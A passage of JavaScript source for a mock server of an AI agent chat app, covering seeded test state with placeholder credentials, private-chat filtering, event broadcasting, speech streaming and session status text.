    `- Most recent request: ${truncate(users.at(-1) ?? 'n/a', 200)}`, '',
    '**Keep in mind**',
    '- The task ledger is preserved verbatim and remains authoritative',
    '- Earlier tool output was dropped: re-read files before editing them',
  ];
  if (instructions) lines.push('', `**Focus requested:** ${instructions}`);
  return lines.join('\n');
}

// ─── state ──────────────────────────────────────────────────────────────────
let state;
const clients = new Set();          // open WsConn
const tokenDevices = new Map();     // token -> device id (from /api/pair)
const revokedTokens = new Set();
const miscTimers = new Set();       // OAuth completion etc.; cleared on reset
function later(ms, fn) {
  const t = setTimeout(() => { miscTimers.delete(t); fn(); }, ms);
  miscTimers.add(t);
  return t;
}
/** Stored secrets (values are write-only), as auth.rs keeps them. */
const seedSecrets = (t0) => new Map([
  ['GITHUB', {
    kind: 'login', value: '', description: 'GitHub', ask: true, hosts: ['github.com'], updated_at: t0 - 6 * DAY, last_used: t0 - 2 * HOUR,
    fields: { username: 'octo-user', password: 'mock-password', totp: 'JBSWY3DPEHPK3PXP' },
  }],
  ['OPENWEATHER_KEY', { kind: 'token', value: 'owm_mock', description: 'OpenWeather API', ask: false, hosts: [], fields: {}, updated_at: t0 - 2 * DAY }],
  ['STRIPE_TEST', {
    kind: 'custom', value: '', description: 'Stripe (test mode)', ask: true, hosts: ['api.stripe.com'], updated_at: t0 - 11 * DAY,
    fields: { api_key: 'sk_test_mock', webhook_secret: 'whsec_mock' },
  }],
  ['SWITCH_ADMIN', {
    kind: 'login', value: '', description: 'Network switches', ask: true, hosts: [], updated_at: t0 - 3 * DAY, last_used: t0 - 9 * HOUR,
    fields: { username: 'admin', password: 'mock-switch-pass' }, bots: [FORGE], on_server: false, on_machines: ['dev_desktop'],
  }],
]);
/** `fresh`: a first run (setup not completed, no default model, no provider signed in). */
function buildState(fresh = false) {
  const t0 = now();
  const providers = markFast(seedProviders());
  const bots = seedBots(t0);
  const sessions = new Map();
  for (const rec of seedSessions(t0, providers, bots)) {
    rec.info.thinking = snapThinking(rec.info.thinking, rec.info.model, providers);
    sessions.set(rec.info.id, rec);
  }
  for (const b of bots) if (b.thinking) b.thinking = snapThinking(b.thinking, b.model ?? { provider: 'anthropic', model: 'claude-sonnet-5-5' }, providers);
  const boards = new Map([['wb_seed7home', {
    id: 'wb_seed7home', session_id: 'ses_wb7c1e5a9f20', title: 'Home network', content: { type: 'html', html: TOPOLOGY_HTML },
    version: 1, created_at: t0 - 85 * MIN, updated_at: t0 - 85 * MIN, by_user: false,
  }]]);
  if (fresh) {
    for (const prov of providers) { prov.authenticated = false; delete prov.account; }
  }
  return {
    serverInfo: { name: 'tessera (mock)', version: VERSION, protocol: 1, bot_chat_access: true, home: HOME, start_folder: fresh ? `${HOME}/Tessera` : HOME, default_model: fresh ? null : { provider: 'anthropic', model: 'claude-sonnet-5-5' }, voice: false, voice_engine: 'auto', voice_talk: true, started_at: Date.now() },
    setupCompleted: !fresh,
    noLocalModels: false,
    lan: false, // the mock pretends to listen on this machine only (SetupStatus.lan, RemoteStatus.lan_urls)
    bind: '127.0.0.1:7878', // where the next start listens (set_server_bind); the mock never really rebinds
    boundAt: '127.0.0.1:7878',
    voice: { enabled: false, provider: 'local', base_url: '', model: '', language: '', has_key: false, engine: 'auto', talk: 'offered', prepare_in_background: true, keep_audio: false, server_model: 'auto', server_voice: '', openai_key: false, openrouter_key: false, openrouter_voice: 'sarah', kept: 0, kept_bytes: 0,
      server: { state: 'installing', preparation: 'queued', error: null, listen: false, speak: false, live: true, model: 'tiny', voice: 'en_US-lessac-medium', voices: [{ id: 'en_US-lessac-medium', label: 'English · Lessac', language: 'en', installed: false, size_bytes: 60000000 }], download_bytes: 147000000, done_bytes: 0, total_bytes: 147000000 } },
    voiceRequests: [],
    voiceKey: null,
    voiceSaveDelay: 0, // race fixture only: editing during a slow voice save
    remote: {
      urls: ['https://tessera.example.com'],
      headers: [['CF-Access-Client-Id', '8f2c1e0a9b7d4c3e.access'], ['CF-Access-Client-Secret', 'mock-5e1f9a8b7c6d5e4f3a2b1c0d9e8f7a6b5c4d3e2f1a0b9c8d7e6f5a4b3c2d1e0f']],
      tunnel: null, // { hostname, tunnel_id } once cloudflare_setup succeeded
      web: { on: false, available: true, door: false }, // "Open Tessera in a web browser"; door: the tunnel's /web Access app
    },
    cloudflareBusy: false,
    webSearch: { search: 'auto', searxng_url: null, headers: new Map(), keys: new Map() }, // header and key values are write-only
    secrets: seedSecrets(t0),
    providers,
    providerKeys: new Map(fresh ? [] : [['anthropic', 'sk-ant-mock']]),
    oauthTimers: new Map(),
    signIns: { going: new Map(), hold: false, legacy: false, taken: false, next: null, codes: 0, asked: [] }, // SIGN-IN (POST /__mock/sign-in)
    sessions,
    bots,
    jobs: seedJobs(t0),
    memory: seedMemory(),
    skills: seedSkills(),
    devices: seedDevices(t0),
    pairingCodes: new Map(),
    mosaics: EMPTY_MOSAICS(),
    boards,                        // whiteboards by id
    boardTokens: new Map(),        // board id -> page token (board_link)
    boardAsks: new Map(),          // ask id -> { boardId, input, resolve(answer) }
    signatures: [],                // signatures "saved" by answered asks (for tests)
    answers: [],                   // every accepted answer_board (for tests)
    sends: [],                     // each `send`: was the chat's tile in the shared layout yet? (GET /__mock/sends)
    // Helpers working (`busy`, per chat in `chats`), the children waiting their turn, the default per chat
    // (`set_helpers` changes it, with steps and minutes) and the server's capacity.
    slots: { enabled: true, busy: 0, queue: [], max: MAX_SUBAGENTS, steps: 40, minutes: 15, capacity: HELPER_CAPACITY, chats: new Map() },
    uploads: new Map(),            // session id -> Set of saved attachment file names
    roles: new Map(),              // model roles other than default: name -> "provider/model" | "@role"
    fitDelay: 1000, fitTook: 1500, // modelMoved
    modelRooms: new Map(),         // "provider/model" -> tokens of the window a chat uses (0: all; automatic = absent)
    modelReplies: new Map(),       // "provider/model" -> longest reply of an own server's model (automatic = absent)
    smallModes: new Map(),         // small model mode set by the user: "provider/model" -> "on" | "off" (auto = absent)
    notes: new Map(),              // the notes library: id -> Note
    noteVersions: new Map(),       // id -> NoteVersion[] kept from before changes (newest first)
    noteAssets: new Map(),         // pictures in notes: name -> bytes (put_note_asset / read_note_asset)
    snapshotWaits: new Map(),      // board_snapshot_request id -> resolve(answer)
    snapshots: [],                 // every board_snapshot a device sent (for tests: GET /__mock/snapshots)
    probes: [],                    // requests that reached /__mock/probe (visuals trying to get out; GET /__mock/probes)
  };
}
function resetState(fresh = false) {
  ahead = 0;
  if (state) {
    for (const rec of state.sessions.values()) {
      rec.turn?.cancel();
      if (rec.compactTimer) clearTimeout(rec.compactTimer);
    }
  }
  for (const t of miscTimers) clearTimeout(t);
  miscTimers.clear();
  revokedTokens.clear();
  state = buildState(fresh);
  prepareMockVoice(state);
  resetClaudeSetup();
}
function publishVoice(route_changed) {
  const { engine, talk } = state.voice;
  if (talk == null) delete state.serverInfo.voice_talk;
  else state.serverInfo.voice_talk = talk === 'offered';
  broadcast({ type: 'voice_changed', engine, voice: state.serverInfo.voice, talk: state.serverInfo.voice_talk, route_changed });
}

function prepareMockVoice(snapshot, manual = false) {
  const server = snapshot.voice.server;
  const revision = snapshot.voicePrepRevision = (snapshot.voicePrepRevision ?? 0) + 1;
  if (!['auto', 'server', 'service'].includes(snapshot.voice.engine) || (!manual && !snapshot.voice.prepare_in_background)) {
    server.preparation = 'off'; server.state = server.listen ? 'ready' : 'missing'; return;
  }
  server.preparation = 'getting_ready'; server.state = 'installing';
  setTimeout(() => {
    if (state !== snapshot || revision !== snapshot.voicePrepRevision) return;
    server.state = server.preparation = 'ready'; server.listen = server.speak = true;
    server.done_bytes = server.total_bytes; server.download_bytes = 0; server.voices[0].installed = true;
    if (['auto', 'server'].includes(state.voice.engine)) state.serverInfo.voice = true;
  }, manual ? 250 : 1200);
}

/**
 * private.rs: a private chat stays on the device that made it. Every event naming it (its session, entries,
 * stream, approvals, notices, notifications, boards, files) goes to that device only; requests naming it from
 * another device fail as if it didn't exist; lists leave it out; signing the device out deletes it.
 */
const privateOwner = (id) => {
  const r = id ? state.sessions.get(id) : null;
  return r?.info.private ? r.owner : undefined;
};
const seesSession = (id, deviceId) => {
  const o = privateOwner(id);
  return o === undefined || o === deviceId;
};
const boardSession = (id) => (state.boards instanceof Map ? state.boards.get(id)?.session_id : undefined);
const eventSession = (e) => e.session?.id ?? e.session_id ?? e.notification?.session_id ?? e.board?.session_id ?? e.file?.session_id ?? (e.board_id ? boardSession(e.board_id) : null) ?? null;
/** The request names a session (or board) another device's private chat owns: not found. */
function privateGuard(params, conn) {
  const sid = typeof params.session_id === 'string' ? params.session_id : null;
  if (sid && !seesSession(sid, conn?.deviceId)) throw notFound(`no session \`${sid}\``);
  const bid = typeof params.board_id === 'string' ? params.board_id : null;
  if (bid && !seesSession(boardSession(bid), conn?.deviceId)) throw notFound(`no whiteboard \`${bid}\``);
}
/** Lists leave out other devices' private chats (and what belongs to them). */
function privateFilter(method, result, conn) {
  const mine = (sid) => !sid || seesSession(sid, conn?.deviceId);
  if (method === 'list_sessions' && Array.isArray(result)) return result.filter((i) => mine(i.id));
  if (method === 'list_session_page') return { ...result, sessions: result.sessions.filter(i => mine(i.id)) };
  if ((method === 'list_boards' || method === 'list_notifications') && Array.isArray(result)) return result.filter((x) => mine(x.session_id));
  if (method === 'pending_notifications' && result && typeof result === 'object')
    return { ...result, new: (result.new ?? []).filter((n) => mine(n.session_id)), waiting: (result.waiting ?? []).filter((w) => mine(w.session_id)) };
  return result;
}
function boardReference(board) {
  const key = { image: 'data', html: 'html', markdown: 'markdown' }[board.content.type];
  return key && board.content[key].length > 32 << 10
    ? { ...board, content_ref: true, content: { ...board.content, [key]: '' } } : board;
}
// A streamed `speak`, as the server sends it: 24 kHz pieces of at most half
// a second, cut 120 ms into each pause and marked there, only to the
// connection that asked, then the reply that ends them. The sentence is
// 1 s of sound, a 300 ms pause and 1.1 s of sound.
async function streamSpeech(operation, conn, mode) {
  const rate = 24000, samples = (seconds) => Math.round(seconds * rate);
  const sound = (seconds) => { const b = Buffer.alloc(samples(seconds) * 2); for (let i = 0; i < b.length / 2; i++) b.writeInt16LE(Math.round(6000 * Math.sin(i * .12)), i * 2); return b; };
  const quiet = (seconds) => Buffer.alloc(samples(seconds) * 2);
  const pieces = [
    { pcm: sound(.5) }, { pcm: sound(.5) }, { pcm: quiet(.12), pause: true },
    { pcm: Buffer.concat([quiet(.18), sound(.32)]) }, { pcm: sound(.5) }, { pcm: sound(.28) },
  ];
  const live = { canceled: false, wake: undefined, cancel() { this.canceled = true; this.wake?.(); } };
  (conn.speaking ??= new Map()).set(operation, live);
  const wait = (ms) => new Promise((resolve) => { const timer = setTimeout(resolve, ms); live.wake = () => { clearTimeout(timer); resolve(); }; });
  // Where the voice stops keeping up, and for how long.
  const stall = { slow: 3, dry: 2 }[mode];
  try {
    await wait(150);
    for (const [seq, piece] of pieces.entries()) {
      if (seq >= 2) await wait(seq === stall ? 2500 : 120);
      if (live.canceled || !clients.has(conn)) throw badRequest('Voice operation canceled.');
      if (mode === 'break' && seq === 3) throw new RpcError('provider', 'The natural voice stopped.');
      conn.send({ event: { type: 'speech_piece', operation, seq, sample_rate: rate, format: 'pcm16', audio: piece.pcm.toString('base64'), ...(piece.pause ? { pause: true } : {}) } });
    }
    return { audio: '', mime: 'audio/pcm', ms: 2400, pieces: pieces.length };
  } finally { conn.speaking.delete(operation); }
}
/** A message for a device that asks for the pictures it shows (store/pictures.rs `tell`): of its big ones it says where they are. */
function tellOfPictures(sid, e) {
  if (!e?.content?.some?.((p) => p.type === 'image' && p.data.length >= 16 << 10)) return e;
  return { ...e, content: e.content.map((p, nth) => {
    if (p.type !== 'image' || p.data.length < 16 << 10) return p;
    const [width, height] = pictureSides(Buffer.from(p.data.slice(0, 1 << 16), 'base64')) ?? [];
    return { ...p, data: { id: `sent:${sid}:${e.seq}.${e.ts}:${nth}`, size: Buffer.byteLength(p.data, 'base64'), ...(width && { width, height }) } };
  }) };
}
/** (Of a PNG and a JPEG, as it is drawn.) */
function pictureSides(b) {
  if (b.readUInt32BE(0) === 0x89504e47) return [b.readUInt32BE(16), b.readUInt32BE(20)];
  for (let i = 2; b[0] === 0xff && b[1] === 0xd8 && i + 9 < b.length; i += 2 + b.readUInt16BE(i + 2)) if (b[i + 1] >= 0xc0 && b[i + 1] <= 0xc3) {
    const sides = [b.readUInt16BE(i + 7), b.readUInt16BE(i + 5)];
    return liesDown(b) ? sides.reverse() : sides;
  }
}
/** A camera's note says to turn this JPEG by a quarter (engine/notify.rs `lies_down`). */
function liesDown(b) {
  const at = b.indexOf('Exif\0\0', 0, 'latin1') + 6, u16 = (i) => (at + i + 2 > b.length ? 0 : b[at] === 0x49 ? b.readUInt16LE(at + i) : b.readUInt16BE(at + i));
  for (let n = 0; at > 5 && n < u16(8); n++) if (u16(10 + n * 12) === 0x0112) return u16(18 + n * 12) >= 5;
  return false;
}
function broadcast(event) {
  const data = Buffer.from(JSON.stringify({ event }));
  const sid = eventSession(event);
  for (const c of clients) if (!sid || seesSession(sid, c.deviceId)) {
    const mine = forFollower(c, event, sid);
    if (!mine) continue;
    if (c.lightEvents && event.type === 'board_updated')
      c.send({ event: { ...event, board: boardReference(event.board) } });
    else if (c.picturesApart && (mine.type === 'entry_added' || mine.type === 'entries_changed'))
      c.send({ event: { ...mine, ...(mine.entry && { entry: tellOfPictures(sid, mine.entry) }), ...(mine.entries && { entries: mine.entries.map((e) => tellOfPictures(sid, e)) }) } });
    else if (mine !== event) c.send({ event: mine });
    else c.sendRaw(data);
  }
}
/** What a page gets of a chat it doesn't hold (server/src/follow.rs): what its lists need, never the words. */
function forFollower(c, event, sid) {
  if (!c.followed || !sid || c.followed.has(sid)) return event;
  const { type, entry, delta } = event;
  if (type === 'tool_output' || type === 'entries_changed') return null;
  if (type === 'entry_added' && entry.kind !== 'notice' && !entry.author?.startsWith('subagent:'))
    return { type: 'entry_noted', session_id: sid, seq: entry.seq, ...(entry.kind === 'tool_result' ? { call_id: entry.call_id } : {}) };
  if (type === 'session_updated') { const { task, ...session } = event.session; return { type, session }; }
  if (type === 'stream_started' || type === 'stream_ended') c.parts.delete(sid);
  if (type !== 'stream_delta') return event;
  const part = `${delta.part} ${delta.index}`;
  if (c.parts.get(sid) === part) return null;
  c.parts.set(sid, part);
  return { ...event, delta: { ...delta, ...(delta.part === 'tool_call' ? { arguments: '' } : { text: '' }) } };
}
// What a chat is doing (`SessionInfo.now`), put together with every change of it as engine/chat_now.rs does,
// with fewer rules for the words: which of them may stand there is the server's business.
const AT_WORK = new Set(['running', 'awaiting_approval', 'compacting']);
/** A message that a turn begins with (proto `starts_answer_turn`): not a helper's report, nor a note of the harness. */
const startsWork = (e) => e.kind === 'user' && !/^(?:subagent:|(?:harness|goal)$)/.test(e.author ?? '');
const NOW_CALLS = { read: 'Reading files', write: 'Writing a file', edit: 'Editing a file', bash: 'Running a command', grep: 'Searching file contents', glob: 'Finding files', job: 'Checking a running task', web_search: 'Searching the web', web_fetch: 'Reading a web page', browser: 'Using the browser', whiteboard: 'Drawing', agent: 'Starting a helper' };
const NOW_FAILED = [
  [/limit/i, 'Usage limit reached', 'Use another model'], [/sign.in|api key/i, "Sign-in doesn't work", 'Sign in again'],
  [/overloaded/i, 'The model is busy', 'Try again'], [/couldn't reach/i, "The model can't be reached", 'Try again'], [/^/, 'Stopped with an error', 'Try again'],
];
/** Why it stopped, and what helps (chat_now.rs `why_stopped`). */
function whyStopped(why) {
  // What the chat says of its model stands in the list too.
  const said = /^(.* (?:is busy|can't be reached|didn't answer))(?:\.\s|\.?$)/.exec(why)?.[1];
  const ended = /^(.* sign-in ended)(?:\.\s|\.?$)/.exec(why)?.[1];
  if (ended) return [ended, 'Sign in'];
  return said ? [said, 'Try again'] : NOW_FAILED.find(([is]) => is.test(why)).slice(1);
}
/** The last sentence a person can read: not one with code in it. */
const ownWords = (md) => String(md ?? '').replace(/```[^]*?```/g, '').split(/(?<=[.!?])\s+|\n+/).map((s) => s.replace(/^[\s#>*-]+|[*_]|[.:\s]+$/g, '')).findLast((s) => s.includes(' ') && !s.includes('`')) ?? '';
/** So long a text is no note between two steps but the answer (`now_writes`): what was said before it is over. */
const answers = (parts) => !parts.some((p) => p.type === 'tool_call') && parts.reduce((n, p) => n + (p.type === 'text' ? p.text.length : 0), 0) > 400;
/** What it deletes counts more than the agent's own words for it. */
function nowWants(a) {
  const reason = String(a.reason ?? '').split('\n')[0], args = a.arguments ?? {}, file = String(args.path ?? args.file_path ?? '').split('/').pop() || 'a file';
  // Claude Code writes its tools' names with a capital.
  const tool = { Bash: 'bash', Write: 'write', Edit: 'edit', WebFetch: 'web_fetch' }[a.tool] ?? a.tool;
  const asked = (says) => says.split(/: | \(|, | and (?=\w+s )/)[0].replace(/^(\w)(\w*?)(?:(?<=sh|ch)es|s) /, (_, first, rest) => `${first.toUpperCase()}${rest} `);
  const deletes = /(?:^|, | and )(deletes .*)/i.exec(reason)?.[1], own = ownWords(args.description).replace(/[?!]$/, '');
  const files = (does, mark) => { const all = [...String(args.patch ?? '').matchAll(mark)].map((m) => m[1].trim().split('/').pop()); return all.length ? `${does} ${all[0]}${all.length > 1 ? ` and ${all.length - 1} more` : ''}` : ''; };
  const patched = [files('Change', /^\*\*\* (?:Add|Update) File:(.*)$/gm), files('Delete', /^\*\*\* Delete File:(.*)$/gm)].filter(Boolean).join(', ');
  if (patched && !deletes) return `${patched.replace(/, Delete/, ', delete')}?`;
  if (deletes || own) return `${deletes ? asked(deletes) : own}?`;
  if (tool === 'schedule' && args.action === 'create' && args.message) return `Set the reminder “${args.message}”?`;
  if (tool === 'schedule') return `${args.action === 'create' ? 'New' : 'Change the'} schedule${args.name ? ` “${args.name}”` : ''}?`;
  if (tool === 'bash' && /^\w+s (?!asks )/.test(reason)) return `${asked(reason)}?`;
  return { write: `Change ${file}?`, edit: `Change ${file}?`, bash: 'Run a command?', web_fetch: 'Open a web page?', browser: 'Open a web page?', agent: 'Start a helper?', folder_setup: "Use this folder's setup?" }[tool] ?? `Use ${tool.replaceAll('_', ' ')}?`;
}
const loginWords = (kind, title) => kind === 'login' ? `Sign in to ${title.replace(/^login (?:of|for|to) | login$/i, '')}`
  : /^(?:token|key|password|code) /i.test(title) ? `Enter the ${title[0].toLowerCase()}${title.slice(1)}` : `Enter your ${title.replace(/^your /i, '')}`;
function tellNow(rec) {
  const { info } = rec, busy = AT_WORK.has(info.status), now = {};
  if (rec.says) return void (info.now = rec.says);
  const turn = rec.entries.slice(rec.entries.findLastIndex((e) => e.kind === 'user' && !e.author) + 1);
  const cards = turn.filter((e) => e.tool === 'save_secret' && e.details?.secret_entry && !e.details.secret_entry.saved);
  const needs = [...rec.approvals.map((a) => ({ kind: 'approval', what: nowWants(a), since: approvalBorn.get(a) ?? Date.now() })), ...(rec.asks ?? []),
    ...cards.map((e) => { const { kind, title } = e.details.secret_entry; return { kind: 'login', what: loginWords(kind, title), since: e.ts }; })];
  if (needs.length) now.needs = needs.sort((a, b) => a.since - b.since);
  // Answered, stopped or outlived: its entry asks nowhere any more.
  for (const kind of ['secret', 'approval']) if (info.now?.needs?.some((n) => newsKind(n) === kind) && !needs.some((n) => newsKind(n) === kind)) forgetNotifications(info.id, kind);
  if (busy) {
    delete rec.done;
    now.since = rec.worksSince ??= Date.now();
    // The step its plan is at, if this turn has touched it (`step_at`).
    const plan = info.task?.updated_at >= now.since - (info.waited_ms ?? 0) ? info.task.plan ?? [] : [];
    const at = ['in_progress', 'blocked', 'pending'].map((status) => plan.findIndex((s) => s.status === status)).find((i) => i >= 0);
    if (at !== undefined && plan.length > 1) now.far = [at + 1, plan.length];
    const step = plan.find((s) => s.status === 'in_progress');
    const own = rec.speaks ? rec.entries.slice(rec.speaks.from) : turn;
    const steps = own.slice(own.findLastIndex((e) => e.kind === 'assistant' && answers(e.content)) + 1).filter((e) => e.kind === 'assistant' && e.content.some((p) => p.type === 'tool_call')).flatMap((e) => e.content);
    const call = steps.findLast((p) => p.type === 'tool_call'), said = steps.filter((p) => p.type === 'text').map((p) => ownWords(p.text)).findLast(Boolean);
    const writes = rec.turn?.phase === 'stream' && !rec.speaks && answers(rec.turn.parts ?? []);
    // What runs, else what ran last until the next: then the agent's own words, and its plan.
    const words = (call) => ownWords((call?.arguments ?? call?.args)?.description) || NOW_CALLS[call?.name];
    const runs = (rec.turn?.runningTools ?? rec.doing?.running_tools)?.at(-1);
    if (info.status === 'compacting') now.doing = 'Shortening the chat history';
    else if (runs && words(runs)) [now.doing, now.step_since] = [words(runs), runs.since];
    else if (writes) now.doing = 'Writing a reply';
    else if (words(call)) [now.doing, now.step_over] = [words(call), own.findLast((e) => e.kind === 'tool_result')?.ts];
    else if (said || ownWords(step?.text) || rec.speaks) now.doing = said || ownWords(step?.text) || `@${rec.speaks.handle} is replying`;
    if (!now.step_over) delete now.step_over;
    delete rec.ended;
  } else {
    if (rec.ended) now[rec.ended.failed ? 'stopped' : 'ended'] = rec.ended.words;
    // (Whatever ended the turn: turn_end.rs.)
    const t = rec.info.task, settled = t?.plan?.filter((s) => ['done', 'skipped'].includes(s.status)).length;
    if (rec.personsGoal && t?.goal) {
      const all = settled === t.plan.length && (t.done_criteria ?? []).every((_, i) => ['met', 'unverifiable'].includes(t.criteria?.[i]?.status));
      now.goal = { reached: all && !!(t.plan.length || t.done_criteria?.length), ...(t.plan.length ? { steps: [settled, t.plan.length] } : {}) };
    }
    // One that ended by itself says how, until somebody was in the chat (inbox.rs `done_until_seen`).
    const told = turn.at(-1);
    if (rec.worksSince && info.status === 'idle' && !['subagent', 'channel'].includes(info.kind) && !info.internal && !rec.helpersAtWork && told?.kind !== 'compaction' && !(told?.kind === 'notice' && /^(Stopped|Paused)/.test(told.text))) {
      const plan = info.task?.updated_at >= rec.worksSince ? info.task.plan ?? [] : [], steps = (...over) => plan.filter((s) => over.includes(s.status)).length;
      rec.done = { at: Date.now(), took: Date.now() - rec.worksSince, ...(steps('done') && steps('done', 'skipped') < plan.length ? { far: [steps('done'), plan.length] } : {}) };
    }
    if (rec.done) now.done = rec.done;
    delete rec.worksSince, delete rec.speaks, delete info.waiting, delete info.waited_ms, delete info.retry_at;
  }
  const asked = [...(rec.turn?.pendingCalls ?? []), ...(rec.turn?.runningTools ?? [])].some((c) => /^(agent|Agent|Task)$/.test(c.name));
  // "3 helpers working", "1 of 3 helpers working", and since when.
  const h = rec.helpers, all = h && `${h.of} ${h.of === 1 ? 'helper' : 'helpers'}`;
  const helpers = !h?.open || (busy && !asked) ? '' : h.busy ? `${h.busy === h.of ? '' : `${h.busy} of `}${all} working` : `${all} waiting`;
  if (helpers) now.step_since = h.since;
  const waits = info.local_model_wait || (busy && info.waiting) || (info.helper_queued && 'Waiting for its turn') || helpers || (!busy && rec.wake?.words);
  if (waits) now.waits = waits;
  const until = busy ? info.waiting && rec.limitUntil : waits && waits === rec.wake?.words && rec.wake.until;
  if (until) now.until = until;
  const paused = !busy && /^(Paused after [^.]*?|Cut off by a restart)(?: in one turn| without anything new)?\./.exec(turn.findLast((e) => e.kind === 'notice')?.text ?? '')?.[1];
  if (paused) [now.stopped, now.helps] = [paused, 'Reply to go on'];
  if (info.status === 'error') {
    [now.stopped, now.helps] = whyStopped(turn.findLast((e) => e.kind === 'notice' && e.level === 'error')?.text ?? '');
  }
  if (Object.keys(now).length) info.now = now;
  else delete info.now;
}
const emitSession = (rec) => {
  tellNow(rec);
  broadcast({ type: 'session_updated', session: rec.info });
  // Its chat says for how many helpers it waits.
  const parent = rec.info.kind === 'subagent' && state.sessions.get(rec.info.parent_id);
  if (!parent) return;
  const at = [...state.sessions.values()].filter((r) => r.info.kind === 'subagent' && r.info.parent_id === parent.info.id && AT_WORK.has(r.info.status));
  const was = parent.helpers, open = at.length, busy = at.filter((r) => !r.info.helper_queued).length;
  if (open === (was?.open ?? 0) && busy === (was?.busy ?? 0)) return;
  // (How many there have been since none was there.)
  parent.helpers = open ? { open, busy, of: Math.max(open, (was?.of ?? 0) + Math.max(0, open - (was?.open ?? 0))), since: was?.since ?? now() } : null;
  emitSession(parent);
};
/** An older server only counts the commands that go on in the background (`MOCK_LEGACY_COMMANDS`). */
const LEGACY_COMMANDS = !!process.env.MOCK_LEGACY_COMMANDS;
/** The commands of a chat that go on without their call (engine/command_steps.rs), by that call. */
function tellCommands(rec) {
  const all = [...rec.commands.values()].map(({ call_id, what, since, waits }) => ({ call_id, ...(what && { what }), since, ...(waits && { waits }) }));
  if (all.length) rec.info.background_jobs = all.length;
  else delete rec.info.background_jobs;
  if (all.length && !LEGACY_COMMANDS) rec.info.commands = all;
  else delete rec.info.commands;
  emitSession(rec);
}
/** `parts`: what it prints from here on, each after its time. */
function goesOn(rec, call, { since = now(), output = '', parts = [], code = 0, waits = false, about = call.args?.description } = {}) {
  const c = { call_id: call.id, what: ownWords(about), since, output, waits };
  (rec.commands ??= new Map()).set(call.id, c);
  tellCommands(rec);
  void (async () => {
    for (const [chunk, ms] of parts) {
      await new Promise((resolve) => later(ms, resolve));
      if (rec.commands.get(call.id) !== c) return;
      if (chunk) printOn(rec, call.id, chunk);
    }
    if (parts.length) endCommand(rec, call.id, { code });
  })();
}
function printOn(rec, id, chunk) {
  const c = rec.commands.get(id);
  // (As the server's `append_output`: a piece that begins with `\r` writes its line anew.)
  c.output = (chunk.startsWith('\r') ? c.output.replace(/[^\n]*$/, '') : c.output) + chunk.replace(/^\r+/, '');
  broadcast({ type: 'tool_output', session_id: rec.info.id, call_id: id, chunk });
}
/** Its end is kept with its step, which is told first: what the agent read of it stays as it was. */
function endCommand(rec, id, { code = 0, by } = {}) {
  const c = rec.commands?.get(id);
  if (!c) return false;
  rec.commands.delete(id);
  const failed = !by && code !== 0, ms = now() - c.since, e = rec.entries.findLast((x) => x.kind === 'tool_result' && x.call_id === id);
  if (e && !LEGACY_COMMANDS) {
    e.details = { ...e.details, background: false, went_on: true, exit_code: by ? null : code, stopped: !!by, failed, duration_ms: ms, output: c.output, ...(by && { by }) };
    rec.historyRevision = (rec.historyRevision ?? 0) + 1;
    broadcast({ type: 'entries_changed', session_id: rec.info.id, entries: [e] });
  }
  if (!AT_WORK.has(rec.info.status) && by !== 'person' && !LEGACY_COMMANDS) {
    const s = Math.round(ms / 1000), what = c.what || 'A command';
    rec.ended = { failed: failed || !!by, words: by ? `${what} was cut off by a restart` : failed ? `${what} failed, exit ${code}` : `${what} finished, ${s < 60 ? `${s}s` : `${Math.floor(s / 60)}m ${s % 60}s`}` };
    // News like the end of a turn, until somebody was in the chat.
    if (!rec.ended.failed && !['subagent', 'channel'].includes(rec.info.kind)) rec.done = { at: now(), took: ms };
  }
  tellCommands(rec);
  // It waits in the notification center and rings nowhere.
  if (rec.ended && !by) addNotification({ title: rec.ended.words, session_id: rec.info.id, from: rec.info.title, kind: rec.ended.failed ? 'error' : 'finished', quiet: true });
  return true;
}
function setBackgroundJobs(rec, count) {
  if (count === (rec.info.background_jobs ?? 0)) return;
  if (count) rec.info.background_jobs = count;
  else delete rec.info.background_jobs;
  emitSession(rec);
}
function setStatus(rec, status) {
  countWait(rec);
  rec.askedAt = status === 'awaiting_approval' ? now() : 0;
  rec.info.status = status;
  emitSession(rec);
}
/** While an approval or a question is open the turn doesn't work (engine.rs `count_wait`). */
function countWait(rec) {
  if (!rec.askedAt) return;
  const ms = now() - rec.askedAt;
  rec.askedAt += ms;
  rec.info.waited_ms = (rec.info.waited_ms ?? 0) + ms;
  if (rec.worksSince) rec.worksSince += ms;
  rec.waited = (rec.waited ?? 0) + ms;
}
function addEntry(rec, body) {
  countWait(rec);
  if (startsWork(body)) {
    delete rec.info.waited_ms;
    if (rec.worksSince) rec.worksSince = now();
  }
  if (body.kind === 'tool_result' && rec.waited) {
    body = { ...body, details: { ...body.details, waited_ms: rec.waited } };
    rec.waited = 0;
  }
  const entry = { seq: ++rec.seq, ts: now(), ...body };
  rec.entries.push(entry);
  const ctx = rec.info.context;
  rec.info.last_seq = entry.seq;
  // Its place in the lists: when the person wrote (and when a turn ends), never for a step.
  if ((entry.kind === 'user' && !entry.author) || rec.info.kind === 'subagent') rec.info.updated_at = entry.ts;
  ctx.tokens = Math.min(ctx.window, ctx.tokens + entryTokens(entry));
  broadcast({ type: 'entry_added', session_id: rec.info.id, entry });
  return entry;
}
function getRec(p) {
  const id = need(p, 'session_id');
  const rec = state.sessions.get(id);
  if (!rec) throw notFound(`Session not found: ${id}`);
  return rec;
}
function createSession({
  kind = 'chat', title = '', cwd = `${HOME}/projects/tessera`, model = null, permission = 'default', thinking = 'auto', bot_id, members = [],
  parent_id, private: priv = false, status = 'idle', role, owner,
} = {}) {
  // Under a private chat: private too, and that chat's device's (engine.rs create_session_ext).
  const parent = parent_id ? state.sessions.get(parent_id) : null;
  if (parent?.info.private) {
    priv = true;
    owner = parent.owner;
  }
  const t = now();
  const m = model ?? state.serverInfo.default_model ?? { provider: 'anthropic', model: 'claude-sonnet-5-5' };
  thinking = snapThinking(thinking, m);
  const info = {
    id: `ses_${hex(6)}`, title, kind, cwd, model: { provider: m.provider, model: m.model }, thinking, permission, status,
    ...(parent_id ? { parent_id } : {}), ...(bot_id ? { bot_id } : {}), ...(role ? { role } : {}), members: [...members],
    created_at: t, updated_at: t, last_seq: 0, usage: zeroUsage(),
    context: { tokens: BASE_CONTEXT, window: windowFor(m), compactions: 0 }, pinned: false, archived: false, preview: '',
    private: priv, steps: 0, fast: false,
  };
  const rec = newRecord(info);
  // private.rs: a private chat is the device's that made it (null: the mock itself, every device sees it).
  if (priv && owner) rec.owner = owner;
  state.sessions.set(info.id, rec);
  emitSession(rec);
  return rec;
}
/** What the user sees queued, in order (engine user_queue): sent now, steers, follow-ups; never harness notes. */
const userQueue = (rec) =>
